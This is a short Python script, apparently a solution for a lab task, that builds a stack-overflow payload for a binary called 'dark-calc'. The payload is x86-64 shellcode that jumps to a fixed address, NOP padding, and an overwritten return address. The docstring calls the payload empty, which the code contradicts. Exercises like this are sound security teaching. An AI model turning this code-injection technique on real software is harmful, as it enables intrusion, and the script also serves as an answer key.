#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys, struct

sc  = b"\xbf\x04\x00\x00\x00"                 
sc += b"\x48\xb8" + struct.pack("<Q", 0x401a87) 
sc += b"\xff\xe0"                              

payload  = sc + b"\x90" * (24 - len(sc))       
payload += struct.pack("<Q", 0x721000800fd0)    
sys.stdout.buffer.write(payload + b"\n")